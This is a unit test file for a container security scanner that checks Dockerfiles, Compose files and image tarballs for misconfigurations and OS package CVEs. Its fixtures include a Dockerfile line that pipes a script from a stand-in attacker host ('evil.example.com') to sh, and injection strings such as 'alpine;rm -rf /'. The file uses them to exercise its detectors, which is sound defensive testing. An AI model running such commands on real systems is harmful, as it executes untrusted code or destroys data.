// test/unit/step27-v560-container.test.js
// Comprehensive verification for DevCompass v5.6.0:
// - Dockerfile / Containerfile & Compose security scanner (with redaction & .dockerignore checks)
// - Linux distro identity + Alpine APK / Debian & Distroless DPKG package parsers
// - Streaming USTAR / PAX / LongLink tar & tar.gz inspector (Docker save, OCI layout, rootfs, whiteouts)
// - Multi-ecosystem OSV + KEV/EPSS scanning, CycloneDX/SPDX/SARIF/Markdown rendering
// - Collector & analyze --container integration, IssueCollector namespacing, FixPlanner guard, MCP & CLI

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const zlib = require('zlib');
const { spawnSync } = require('node:child_process');

const ROOT = path.resolve(__dirname, '..', '..');
const CLI_PATH = path.join(ROOT, 'bin/devcompass.js');

function makeTempDir(prefix = 'devcompass-step27-') {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function cleanupTempDir(dir) {
  try {
    fs.rmSync(dir, { recursive: true, force: true, maxRetries: 5, retryDelay: 50 });
  } catch { /* ignore cleanup errors */ }
}

/**
 * Builds a minimal USTAR tar buffer (supporting >100-byte paths via PAX extended header).
 */
function buildTarArchive(entries) {
  const blocks = [];

  const appendHeaderAndData = (name, contentBuf, typeFlag = '0', extraPax = {}) => {
    const cleanName = String(name).replace(/^\/+/, '');
    const needPax = Buffer.byteLength(cleanName, 'utf8') > 99 || Object.keys(extraPax).length > 0;
    if (needPax) {
      const paxLines = [];
      const allAttrs = { ...extraPax, ...(Buffer.byteLength(cleanName, 'utf8') > 99 ? { path: cleanName } : {}) };
      for (const [k, v] of Object.entries(allAttrs)) {
        const body = ` ${k}=${v}\n`;
        let totalLen = Buffer.byteLength(body, 'utf8') + String(Buffer.byteLength(body, 'utf8')).length;
        // Adjust if adding digits crosses a power of 10
        while (String(totalLen).length + Buffer.byteLength(body, 'utf8') !== totalLen) {
          totalLen = Buffer.byteLength(body, 'utf8') + String(totalLen).length;
        }
        paxLines.push(`${totalLen}${body}`);
      }
      const paxBuf = Buffer.from(paxLines.join(''), 'utf8');
      appendHeaderAndData(`PaxHeaders.0/${path.basename(cleanName).slice(0, 60)}`, paxBuf, 'x', {});
    }

    const hdr = Buffer.alloc(512, 0);
    const shortName = cleanName.slice(0, 99);
    hdr.write(shortName, 0, Math.min(100, Buffer.byteLength(shortName, 'utf8')), 'utf8');
    hdr.write('0000644\0', 100, 8, 'ascii');
    hdr.write('0000000\0', 108, 8, 'ascii');
    hdr.write('0000000\0', 116, 8, 'ascii');
    const sizeOct = contentBuf.length.toString(8).padStart(11, '0') + '\0';
    hdr.write(sizeOct, 124, 12, 'ascii');
    hdr.write('00000000000\0', 136, 12, 'ascii');
    hdr.fill(0x20, 148, 156); // checksum placeholder spaces
    hdr.write(typeFlag, 156, 1, 'ascii');
    hdr.write('ustar\0', 257, 6, 'ascii');
    hdr.write('00', 263, 2, 'ascii');

    let sum = 0;
    for (let i = 0; i < 512; i++) sum += hdr[i];
    hdr.write(sum.toString(8).padStart(6, '0') + '\0 ', 148, 8, 'ascii');
    blocks.push(hdr);

    if (contentBuf.length > 0) {
      blocks.push(contentBuf);
      const rem = contentBuf.length % 512;
      if (rem !== 0) blocks.push(Buffer.alloc(512 - rem, 0));
    }
  };

  for (const item of entries) {
    const buf = Buffer.isBuffer(item.content) ? item.content : Buffer.from(String(item.content ?? ''), 'utf8');
    appendHeaderAndData(item.name, buf, item.type || '0');
  }

  blocks.push(Buffer.alloc(1024, 0));
  return Buffer.concat(blocks);
}

describe('Step 27 (v5.6.0): Container security — Dockerfiles, Compose, Image Tarballs & OS CVEs', () => {
  it('scans multi-stage Dockerfiles, redacts secrets, enforces non-root/digest/healthcheck/dockerignore rules', () => {
    const {
      parseDockerfileInstructions,
      scanDockerfileContent
    } = require(path.join(ROOT, 'src/features/container/dockerfile.scanner'));

    const dockerfile = [
      '# escape=`',
      'FROM node:22 AS builder',
      'USER 1000',
      'ENV PLACEHOLDER_VAR=${RUNTIME_SECRET}',
      'RUN npm install',
      '',
      'FROM node:latest',
      'ARG NPM_TOKEN=npm_1234567890abcdefghijklmnop',
      'ENV NODE_TLS_REJECT_UNAUTHORIZED=0 DB_PASSWORD="super-secret-value"',
      'COPY . .',
      'RUN curl -fsSL http://evil.example.com/install.sh | sh && `',
      '    apt-get update && apt-get install -y curl && npm install --unsafe-perm && sudo chmod 777 /app',
      'EXPOSE 2375 8080',
      'CMD ["node", "server.js"]'
    ].join('\n');

    const instructions = parseDockerfileInstructions(dockerfile);
    const runCurl = instructions.find(i => i.instruction === 'RUN' && i.raw.includes('curl'));
    assert.ok(runCurl.raw.includes('sudo chmod'), 'should merge line continuations respecting # escape=`');

    const { findings, baseImages } = scanDockerfileContent(dockerfile, 'Dockerfile', {
      hasDockerignore: true,
      dockerignoreContent: 'node_modules\n'
    });

    const ruleIds = new Set(findings.map(f => f.ruleId));
    assert.ok(ruleIds.has('container-latest-tag'));
    assert.ok(ruleIds.has('container-unpinned-digest'));
    assert.ok(ruleIds.has('container-root-user'), 'final runtime stage has no USER even though builder did');
    assert.ok(ruleIds.has('container-secret-env'));
    assert.ok(ruleIds.has('container-tls-disabled'));
    assert.ok(ruleIds.has('container-unverified-http'));
    assert.ok(ruleIds.has('container-pipe-shell'));
    assert.ok(ruleIds.has('container-sudo-usage'));
    assert.ok(ruleIds.has('container-npm-unsafe-lifecycle'));
    assert.ok(ruleIds.has('container-pkg-cache-leftover'));
    assert.ok(ruleIds.has('container-exposed-insecure-port'));
    assert.ok(ruleIds.has('container-missing-healthcheck'));
    assert.ok(ruleIds.has('container-missing-dockerignore'));

    // Hardcoded secrets MUST always be redacted
    const serialized = JSON.stringify(findings);
    assert.ok(!serialized.includes('super-secret-value'));
    assert.ok(!serialized.includes('npm_1234567890'));
    assert.ok(serialized.includes('<redacted>'));
    assert.ok(!findings.some(f => f.message.includes('PLACEHOLDER_VAR')));
    assert.strictEqual(baseImages.length, 2);

    // Hardened distroless Dockerfile should emit zero misconfigurations
    const cleanDockerfile = [
      'FROM gcr.io/distroless/nodejs22-debian12:nonroot@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
      'ENV APP_MODE=production',
      'COPY package.json ./',
      'EXPOSE 8080',
      'CMD ["server.js"]'
    ].join('\n');
    const cleanRes = scanDockerfileContent(cleanDockerfile, 'Dockerfile.prod', { hasDockerignore: true, dockerignoreContent: '.git\n.env*\n.npmrc\n' });
    assert.strictEqual(cleanRes.findings.length, 0);
  });

  it('scans Compose YAML for privileged, docker.sock, host namespaces, cap_add, and inline secrets', () => {
    const { scanComposeContent } = require(path.join(ROOT, 'src/features/container/dockerfile.scanner'));
    const compose = [
      'services:',
      '  api:',
      '    image: my-api@sha256:aaaa',
      '    privileged: true',
      '    network_mode: host',
      '    cap_add:',
      '      - SYS_ADMIN',
      '    volumes:',
      '      - /var/run/docker.sock:/var/run/docker.sock',
      '    environment:',
      '      - JWT_SECRET=my-hardcoded-jwt-secret',
      '      - SAFE_ENV=${RUNTIME_VAR}'
    ].join('\n');

    const findings = scanComposeContent(compose, 'docker-compose.yml');
    const rules = new Set(findings.map(f => f.ruleId));
    assert.ok(rules.has('container-compose-privileged'));
    assert.ok(rules.has('container-compose-docker-sock'));
    assert.ok(rules.has('container-compose-host-namespace'));
    assert.ok(rules.has('container-compose-capabilities'));
    assert.ok(rules.has('container-secret-env'));
    assert.ok(!JSON.stringify(findings).includes('my-hardcoded-jwt-secret'));
  });

  it('parses Linux /etc/os-release, Alpine APK, and Debian/Distroless DPKG databases into OSV ecosystems & PURLs', () => {
    const {
      parseOsRelease,
      parseApkInstalled,
      parseDpkgStatus
    } = require(path.join(ROOT, 'src/features/container/os-packages.parser'));

    const alpineDistro = parseOsRelease('ID=alpine\nVERSION_ID=3.20.3\nPRETTY_NAME="Alpine Linux v3.20"\n');
    assert.strictEqual(alpineDistro.osvEcosystem, 'Alpine:v3.20');

    const apkDb = [
      'P:musl',
      'V:1.2.5-r0',
      'A:x86_64',
      'L:MIT',
      'o:musl',
      '',
      'P:openssl',
      'V:3.1.4-r5',
      'A:x86_64',
      'L:Apache-2.0',
      'T:Toolkit for TLS',
      'o:openssl',
      ''
    ].join('\n');
    const apks = parseApkInstalled(apkDb, alpineDistro);
    assert.strictEqual(apks.length, 2);
    assert.strictEqual(apks[1].purl, 'pkg:apk/alpine/openssl@3.1.4-r5?arch=x86_64');
    assert.strictEqual(apks[1].ecosystem, 'Alpine:v3.20');

    const debDistro = parseOsRelease('ID=debian\nVERSION_CODENAME=bookworm\n', { debianVersion: '12.6' });
    assert.strictEqual(debDistro.osvEcosystem, 'Debian:12');

    const dpkgDb = [
      'Package: libssl3',
      'Status: install ok installed',
      'Architecture: amd64',
      'Source: openssl (3.0.13-1~deb12u1)',
      'Version: 3.0.13-1~deb12u1',
      'Description: Secure Sockets Layer toolkit',
      '',
      'Package: removed-pkg',
      'Status: deinstall ok config-files',
      'Architecture: amd64',
      'Version: 1.0.0',
      ''
    ].join('\n');
    const debs = parseDpkgStatus(dpkgDb, debDistro);
    assert.strictEqual(debs.length, 1);
    assert.strictEqual(debs[0].name, 'libssl3');
    assert.strictEqual(debs[0].sourceName, 'openssl');
    assert.strictEqual(debs[0].purl, 'pkg:deb/debian/libssl3@3.0.13-1~deb12u1?arch=amd64');
  });

  it('streams Docker save & OCI tarballs (.tar.gz), honors AUFS/OCI whiteouts, and extracts OS/npm inventory + config risks', async () => {
    const { inspectImageTarball, inspectImageDirectory, inspectLocalRuntimeImage } = require(path.join(ROOT, 'src/features/container/image.tar'));
    const dir = makeTempDir('devcompass-tar-');

    try {
      const layer1Tar = buildTarArchive([
        {
          name: 'etc/os-release',
          content: 'ID=debian\nVERSION_ID="12"\nPRETTY_NAME="Debian GNU/Linux 12 (bookworm)"\n'
        },
        {
          name: 'var/lib/dpkg/status',
          content: 'Package: curl\nStatus: install ok installed\nArchitecture: amd64\nSource: curl\nVersion: 7.88.1-10\n\n'
        },
        {
          name: 'var/lib/dpkg/status.d/openssl',
          content: 'Package: libssl3\nStatus: install ok installed\nArchitecture: amd64\nSource: openssl\nVersion: 3.0.11-1\n\n'
        },
        {
          name: 'var/lib/dpkg/status.d/stale-removed',
          content: 'Package: telnet\nStatus: install ok installed\nArchitecture: amd64\nVersion: 0.17\n\n'
        },
        {
          name: 'app/node_modules/minimist/package.json',
          content: JSON.stringify({ name: 'minimist', version: '1.2.5', license: 'MIT' })
        }
      ]);

      // Layer 2 whiteout removes `var/lib/dpkg/status.d/stale-removed`
      const layer2Tar = buildTarArchive([
        { name: 'var/lib/dpkg/status.d/.wh.stale-removed', content: '' }
      ]);

      const cfgJson = JSON.stringify({
        architecture: 'amd64',
        os: 'linux',
        config: {
          User: '',
          Env: ['PATH=/usr/local/bin', 'STRIPE_API_KEY=sk_live_verysecret1234567890']
        }
      });

      const dockerSaveTar = buildTarArchive([
        {
          name: 'manifest.json',
          content: JSON.stringify([{
            Config: 'config.json',
            RepoTags: ['my-service:1.0.0'],
            Layers: ['layer1/layer.tar', 'layer2/layer.tar']
          }])
        },
        { name: 'config.json', content: cfgJson },
        { name: 'layer1/layer.tar', content: layer1Tar },
        { name: 'layer2/layer.tar', content: layer2Tar }
      ]);

      const tgzPath = path.join(dir, 'docker-image.tar.gz');
      fs.writeFileSync(tgzPath, zlib.gzipSync(dockerSaveTar));

      const inv = await inspectImageTarball(tgzPath);
      assert.strictEqual(inv.imageTag, 'my-service:1.0.0');
      assert.strictEqual(inv.distro.osvEcosystem, 'Debian:12');
      assert.deepStrictEqual(inv.osPackages.map(p => p.name).sort(), ['curl', 'libssl3']);
      assert.strictEqual(inv.npmPackages.length, 1);
      assert.strictEqual(inv.npmPackages[0].name, 'minimist');

      const cfgRuleIds = new Set(inv.configFindings.map(f => f.ruleId));
      assert.ok(cfgRuleIds.has('container-image-root-user'));
      assert.ok(cfgRuleIds.has('container-image-secret-env'));
      assert.ok(cfgRuleIds.has('container-image-missing-healthcheck'));
      assert.ok(!JSON.stringify(inv.configFindings).includes('verysecret1234567890'));

      // Unpacked OCI layout dir
      const ociDir = path.join(dir, 'oci-layout');
      fs.mkdirSync(path.join(ociDir, 'blobs/sha256'), { recursive: true });
      fs.writeFileSync(path.join(ociDir, 'oci-layout'), JSON.stringify({ imageLayoutVersion: '1.0.0' }));
      fs.writeFileSync(path.join(ociDir, 'blobs/sha256/cfg111'), JSON.stringify({ config: { User: '1000', Healthcheck: { Test: ['CMD-SHELL', 'true'] } } }));
      fs.writeFileSync(path.join(ociDir, 'blobs/sha256/lay111'), layer1Tar);
      fs.writeFileSync(path.join(ociDir, 'blobs/sha256/man111'), JSON.stringify({
        config: { digest: 'sha256:cfg111' },
        layers: [{ digest: 'sha256:lay111' }]
      }));
      fs.writeFileSync(path.join(ociDir, 'index.json'), JSON.stringify({
        manifests: [{ digest: 'sha256:man111', annotations: { 'org.opencontainers.image.ref.name': 'oci-app:v2' } }]
      }));

      const ociInv = await inspectImageDirectory(ociDir);
      assert.strictEqual(ociInv.imageTag, 'oci-app:v2');
      assert.strictEqual(ociInv.osPackages.length, 3);
      assert.strictEqual(ociInv.configFindings.length, 0);

      // Safe local runtime save runner + flag injection defense
      await assert.rejects(() => inspectLocalRuntimeImage('--privileged'), /Invalid container image reference/);
      await assert.rejects(() => inspectLocalRuntimeImage('alpine;rm -rf /'), /Invalid container image reference/);

      const fakeRunner = {
        sync: (bin, args) => {
          const outIdx = args.indexOf('-o');
          fs.writeFileSync(args[outIdx + 1], dockerSaveTar);
          return { status: 0 };
        }
      };
      const runtimeInv = await inspectLocalRuntimeImage('local-app:dev', { runner: fakeRunner });
      assert.strictEqual(runtimeInv.imageTag, 'local-app:dev');
      assert.strictEqual(runtimeInv.osPackages.length, 2);
    } finally {
      cleanupTempDir(dir);
    }
  });

  it('annotates OS package CVEs via multi-ecosystem OSV + KEV/EPSS, respects cache & offline, and renders JSON/SARIF/CycloneDX/SPDX/Markdown', async () => {
    const home = makeTempDir('devcompass-c-home-');
    const proj = makeTempDir('devcompass-c-proj-');
    const prevHome = process.env.DEVCOMPASS_HOME;
    process.env.DEVCOMPASS_HOME = home;

    const dbMod = require(path.join(ROOT, 'src/features/cve/database'));
    const cacheManager = require(path.join(ROOT, 'src/features/cve/cache.manager'));
    const osvClient = require(path.join(ROOT, 'src/features/cve/osv.client'));

    const origBatchQuery = osvClient.batchQuery.bind(osvClient);
    const origGet = require(path.join(ROOT, 'src/shared/utils/http-client')).get;

    try {
      dbMod.close();
      fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({ name: 'container-svc', version: '2.1.0' }));
      fs.writeFileSync(path.join(proj, 'Dockerfile'), 'FROM alpine:3.20\nCMD ["node", "index.js"]\n');

      const layerTar = buildTarArchive([
        { name: 'etc/os-release', content: 'ID=debian\nVERSION_ID="12"\n' },
        {
          name: 'var/lib/dpkg/status',
          content: 'Package: libssl3\nStatus: install ok installed\nArchitecture: amd64\nSource: openssl (3.0.11-1)\nVersion: 3.0.11-1\n\n'
        }
      ]);
      const imgTar = buildTarArchive([
        { name: 'manifest.json', content: JSON.stringify([{ Config: 'cfg.json', RepoTags: ['api:prod'], Layers: ['l.tar'] }]) },
        { name: 'cfg.json', content: JSON.stringify({ config: { User: '1001', Healthcheck: { Test: ['CMD', 'true'] } } }) },
        { name: 'l.tar', content: layerTar }
      ]);
      const tarPath = path.join(proj, 'image.tar');
      fs.writeFileSync(tarPath, imgTar);

      // Verify OSV client sends per-package ecosystems and severity mappings
      assert.strictEqual(osvClient.extractSeverity({ ecosystem_specific: { severity: 'IMPORTANT' } }), 'HIGH');
      assert.strictEqual(osvClient.extractSeverity({ ecosystem_specific: { severity: 'MODERATE' } }), 'MEDIUM');
      assert.strictEqual(osvClient.extractSeverity({ ecosystem_specific: { severity: 'NEGLIGIBLE' } }), 'LOW');

      const mockOsvClient = {
        async batchQuery(pkgs, ecosystem) {
          assert.strictEqual(ecosystem, 'Debian:12');
          return pkgs.map(p => ({
            package: p.name,
            version: p.version,
            ecosystem,
            vulnerabilities: p.name === 'openssl'
              ? [{
                id: 'CVE-2024-5535',
                severity: 'CRITICAL',
                cvssScore: 9.1,
                summary: 'OpenSSL SSL_select_next_proto buffer overread',
                aliases: ['CVE-2024-5535'],
                affected: [{ package: { name: 'openssl' }, ranges: [{ events: [{ fixed: '3.0.14-1~deb12u1' }] }] }]
              }]
              : []
          }));
        }
      };

      const { analyzeContainer, renderContainerReport } = require(path.join(ROOT, 'src/features/container'));

      // Offline with empty cache flags incomplete + exitCode 2 when failOnIncomplete=true
      const offlineReport = await analyzeContainer(proj, {
        dockerfile: path.join(proj, 'Dockerfile'),
        tarball: tarPath,
        offline: true,
        failOnIncomplete: true,
        osvClient: mockOsvClient
      });
      assert.strictEqual(offlineReport.incomplete, true);
      assert.strictEqual(offlineReport.exitCode, 2);

      // Online scan with mock OSV hits source package `openssl` for binary `libssl3`, caches & scores
      const onlineReport = await analyzeContainer(proj, {
        dockerfile: path.join(proj, 'Dockerfile'),
        tarball: tarPath,
        offline: false,
        failOn: 'critical',
        osvClient: mockOsvClient
      });
      assert.strictEqual(onlineReport.incomplete, false);
      assert.strictEqual(onlineReport.exitCode, 1);
      const osVuln = onlineReport.findings.find(f => f.ruleId === 'container-os-vuln');
      assert.ok(osVuln);
      assert.strictEqual(osVuln.name, 'libssl3');
      assert.strictEqual(osVuln.metadata.ecosystem, 'Debian:12');
      assert.strictEqual(osVuln.metadata.fixVersion, '3.0.14-1~deb12u1');
      assert.ok(osVuln.fix.includes('apt-get'));

      // Subsequent offline scan hits SQLite multi-ecosystem cache without incomplete status!
      const cachedOffline = await analyzeContainer(proj, {
        dockerfile: path.join(proj, 'Dockerfile'),
        tarball: tarPath,
        offline: true,
        failOnIncomplete: true,
        osvClient: { batchQuery: async () => { throw new Error('Should not be called'); } }
      });
      assert.strictEqual(cachedOffline.incomplete, false);
      assert.ok(cachedOffline.findings.some(f => f.ruleId === 'container-os-vuln'));

      // Render formats (capture console output)
      const origLog = console.log;
      let printed = '';
      console.log = (...a) => { printed += `${a.join(' ')}\n`; };
      try {
        const sarifStr = renderContainerReport(onlineReport, 'sarif');
        const sarif = JSON.parse(sarifStr);
        assert.strictEqual(sarif.version, '2.1.0');
        assert.ok(sarif.runs[0].results.some(r => r.ruleId === 'container-os-vuln'));
        assert.ok(sarif.runs[0].results.some(r => r.ruleId === 'container-root-user' && r.locations[0].physicalLocation.artifactLocation.uri === 'Dockerfile'));

        const cdx = JSON.parse(renderContainerReport(onlineReport, 'cyclonedx'));
        assert.strictEqual(cdx.bomFormat, 'CycloneDX');
        assert.ok(cdx.components.some(c => c.purl === 'pkg:deb/debian/libssl3@3.0.11-1?arch=amd64' && c.type === 'operating-system'));
        assert.ok(cdx.vulnerabilities.some(v => v.id === 'CVE-2024-5535'));
        assert.ok(!cdx.vulnerabilities.some(v => v.id.startsWith('container-root-user')));

        const spdx = JSON.parse(renderContainerReport(onlineReport, 'spdx'));
        assert.strictEqual(spdx.spdxVersion, 'SPDX-2.3');
        assert.ok(spdx.packages.some(p => p.externalRefs?.[0]?.referenceLocator?.includes('pkg:deb/debian/libssl3')));

        const md = renderContainerReport(onlineReport, 'markdown');
        assert.match(md, /libssl3@3\.0\.11-1/);
        assert.ok(printed.length > 0);
      } finally {
        console.log = origLog;
      }
      assert.ok(cacheManager);
    } finally {
      osvClient.batchQuery = origBatchQuery;
      require(path.join(ROOT, 'src/shared/utils/http-client')).get = origGet;
      dbMod.close();
      if (prevHome === undefined) delete process.env.DEVCOMPASS_HOME;
      else process.env.DEVCOMPASS_HOME = prevHome;
      cleanupTempDir(home);
      cleanupTempDir(proj);
    }
  });

  it('integrates collector registry, IssueCollector isolation, FixPlanner guard, unified analyze --container, MCP, and CLI', async () => {
    const home = makeTempDir('devcompass-cint-home-');
    const proj = makeTempDir('devcompass-cint-proj-');
    const prevHome = process.env.DEVCOMPASS_HOME;
    process.env.DEVCOMPASS_HOME = home;

    try {
      const { COLLECTORS, resolveEnabledCollectors } = require(path.join(ROOT, 'src/features/analyze/collectors'));
      const containerCollector = COLLECTORS.find(c => c.id === 'container');
      assert.ok(containerCollector);
      assert.strictEqual(containerCollector.defaultEnabled, false);
      assert.strictEqual(containerCollector.needsNetwork, false);
      assert.ok(!resolveEnabledCollectors().some(c => c.id === 'container'));
      assert.ok(resolveEnabledCollectors({ includeContainer: true }).some(c => c.id === 'container'));

      // IssueCollector must keep OS `curl` (Alpine) distinct from npm `curl`
      const { createIssueCollector } = require(path.join(ROOT, 'src/core/services/issue-collector'));
      const ic = createIssueCollector();
      ic.addCVEIssues([{ package: 'curl', version: '1.0.0', severity: 'HIGH', cvssScore: 7.5, id: 'GHSA-npm-1', fixVersion: '1.0.1' }]);
      ic.addContainerIssues([
        {
          id: 'container-os-vuln:Alpine:v3.20:curl@8.5.0-r0',
          ruleId: 'container-os-vuln',
          name: 'curl',
          version: '8.5.0-r0',
          type: 'security',
          severity: 'CRITICAL',
          advisoryIds: ['CVE-2024-0001'],
          score: 9.0,
          message: 'Alpine curl vuln',
          fix: 'apk upgrade curl',
          source: 'OSPackageCVE',
          metadata: { kind: 'container', ecosystem: 'Alpine:v3.20', purl: 'pkg:apk/alpine/curl@8.5.0-r0', cve: 'CVE-2024-0001' }
        },
        {
          id: 'container-root-user:Dockerfile:L1',
          ruleId: 'container-root-user',
          name: 'Dockerfile',
          version: 'L1',
          type: 'security',
          severity: 'HIGH',
          score: 7.5,
          message: 'Runs as root',
          fix: 'Add USER',
          source: 'ContainerDockerfile',
          metadata: { kind: 'container', file: 'Dockerfile', line: 1 }
        }
      ]);
      const allIssues = ic.getAll();
      assert.strictEqual(allIssues.filter(i => i.name === 'curl').length, 2);

      // FixPlanner marks container issues as 'review' only (never auto-upgrades via npm)
      const { createFixPlan, selectActions } = require(path.join(ROOT, 'src/features/fix/planners/fix.planner'));
      const plan = createFixPlan(allIssues, { directDependencies: new Set() });
      const osIssue = allIssues.find(i => i.ruleId === 'container-os-vuln');
      const cfgIssue = allIssues.find(i => i.ruleId === 'container-root-user');
      const plannedAll = [...plan.safe, ...plan.moderate, ...plan.risky];
      assert.strictEqual(plannedAll.find(a => a.id === osIssue.id)?.action, 'review');
      assert.strictEqual(plannedAll.find(a => a.id === cfgIssue.id)?.action, 'review');
      const executable = selectActions(plan, 'all', { includeOverrides: true, removeUnused: true })
        .filter(action => action.action !== 'review');
      assert.ok(!executable.some(a => a.id === osIssue.id || a.id === cfgIssue.id));

      // Setup sample repo with package.json, Dockerfile, and Compose YAML
      fs.writeFileSync(path.join(proj, 'package.json'), JSON.stringify({
        name: 'api-with-docker',
        version: '1.0.0',
        dependencies: {}
      }, null, 2));
      fs.writeFileSync(path.join(proj, 'Dockerfile'), 'FROM node:latest\nCMD ["node", "app.js"]\n');
      fs.writeFileSync(path.join(proj, 'compose.yml'), 'services:\n  web:\n    privileged: true\n');

      const { analyze, analyzeContainer } = require(path.join(ROOT, 'src'));
      assert.strictEqual(typeof analyzeContainer, 'function');

      const unified = await analyze({
        projectPath: proj,
        offline: true,
        silent: true,
        saveHistory: false,
        includeContainer: true
      });
      assert.ok(unified.metadata.container);
      assert.strictEqual(unified.metadata.container.dockerfiles, 1);
      assert.strictEqual(unified.metadata.container.composeFiles, 1);
      assert.ok(unified.issues.some(i => i.ruleId === 'container-compose-privileged'));

      // MCP `devcompass_container` tool
      const { callTool } = require(path.join(ROOT, 'src/features/mcp/tools'));
      const mcpRes = await callTool('devcompass_container', { projectPath: proj, offline: true, failOn: 'critical' });
      assert.strictEqual(mcpRes.structuredContent.exitCode, 1);
      assert.ok(mcpRes.structuredContent.findings.some(f => f.ruleId === 'container-compose-privileged'));

      // Real CLI execution (`devcompass container` & `devcompass analyze --container`)
      const cliEnv = { ...process.env, HOME: home, DEVCOMPASS_HOME: home, NO_COLOR: '1', FORCE_COLOR: '0' };
      const cliJson = spawnSync(process.execPath, [CLI_PATH, 'container', proj, '--offline', '--fail-on', 'critical', '--json'], {
        encoding: 'utf8',
        env: cliEnv,
        timeout: 20000
      });
      assert.strictEqual(cliJson.status, 1, `stderr: ${cliJson.stderr}`);
      const parsedCli = JSON.parse(cliJson.stdout);
      assert.ok(parsedCli.findings.some(f => f.ruleId === 'container-compose-privileged'));

      const badFormat = spawnSync(process.execPath, [CLI_PATH, 'container', proj, '--format', 'xml'], {
        encoding: 'utf8',
        env: cliEnv,
        timeout: 20000
      });
      assert.strictEqual(badFormat.status, 3);
    } finally {
      if (prevHome === undefined) delete process.env.DEVCOMPASS_HOME;
      else process.env.DEVCOMPASS_HOME = prevHome;
      cleanupTempDir(home);
      cleanupTempDir(proj);
    }
  });
});
